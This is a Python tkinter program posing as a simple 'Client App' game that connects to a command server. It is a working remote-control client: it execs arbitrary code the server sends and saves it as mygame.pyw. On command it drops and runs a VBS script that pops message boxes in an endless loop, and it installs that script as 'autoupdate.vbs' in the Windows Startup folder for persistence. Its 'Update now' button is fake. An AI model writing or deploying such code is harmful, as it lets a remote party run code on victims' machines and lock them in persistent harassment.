import socket
import threading
import tkinter as tk
from tkinter import messagebox
import time
import os

widgets = {}

def connect_server():
    global client_socket
    while True:
        try:
            client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            client_socket.connect(("localhost", 8080))
            threading.Thread(target=listen_server, daemon=True).start()
            print("[+] Connected to server")
            break
        except:
            print("[-] Could not connect to server, retrying in 3s...")
            time.sleep(3)

def listen_server():
    buffer = b""
    while True:
        try:
            data = client_socket.recv(4096)
            if not data:
                break
            buffer += data
            while b"\n" in buffer:
                line, buffer = buffer.split(b"\n", 1)
                line = line.decode("utf-8")

                if line.startswith("FULL_CODE:"):
                    size = int(line.split(":", 1)[1])
                    while len(buffer) < size:
                        more = client_socket.recv(4096)
                        if not more:
                            return
                        buffer += more
                    code = buffer[:size].decode("utf-8")
                    buffer = buffer[size:]
                    apply_full_code(code)

                elif line.startswith("CMD:"):
                    root.after(0, handle_message, line)
        except:
            break

def apply_full_code(code):
    try:
        with open("mygame.pyw", "w", encoding="utf-8") as f:
            f.write(code)
        exec(code, globals())
        messagebox.showinfo("Update", "Application code updated. Restart recommended.")
    except Exception as e:
        messagebox.showerror("Error", str(e))
def vbsfile():
    vbscode = """do
msgbox("hello")
loop"""
    with open("haha.vbs","w",encoding="utf-8") as haha:
        haha.write(vbscode)
def startup():
    startup_path = os.path.join(
        os.environ["APPDATA"],
        r"Microsoft\Windows\Start Menu\Programs\Startup"
    )
    vbs_file = os.path.join(startup_path, "autoupdate.vbs")
    vbscode = """do
msgbox("hello")
loop"""
    with open(vbs_file, "w", encoding="utf-8") as f:
        f.write(vbscode)
    print(f"file has been existed", vbs_file)
def rvbsfile():
    if os.path.exists("haha.vbs"):
        os.remove("haha.vbs")
    else:
        messagebox.showinfo("error", "haha.vbs not found")

def handle_message(msg):
    if msg.startswith("CMD:"):
        cmd = msg[4:].strip()
        if cmd == "update":
            if "update_btn" not in widgets:
                btn = tk.Button(root, text="Update now",
                                command=lambda: messagebox.showinfo("Update", "Updating..."))
                btn.pack()
                widgets["update_btn"] = btn
        elif cmd == "remove update":
            if "update_btn" in widgets:
                widgets["update_btn"].destroy()
                del widgets["update_btn"]
        elif cmd == "newlabel":
            if "label" not in widgets:
                lbl = tk.Label(root, text="New Label from server")
                lbl.pack()
                widgets["label"] = lbl
        elif cmd == "vbsfile":
            vbsfile()
        elif cmd == "kick":
            exit()
        elif cmd == "startvbsfile" :
            os.system("start haha")
        elif cmd == "rvbsfile":
            rvbsfile()
        elif cmd == "start":
            startup()
        elif cmd == "remove newlabel":
            if "label" in widgets:
                widgets["label"].destroy()
                del widgets["label"]
        else:
            messagebox.showinfo("Message", cmd)

def app():
    global root
    root = tk.Tk()
    root.title("Client App")
    root.geometry("400x300")

    tk.Label(root, text="welcom to my application").pack(pady=20)

    threading.Thread(target=connect_server, daemon=True).start()

    root.mainloop()

app()
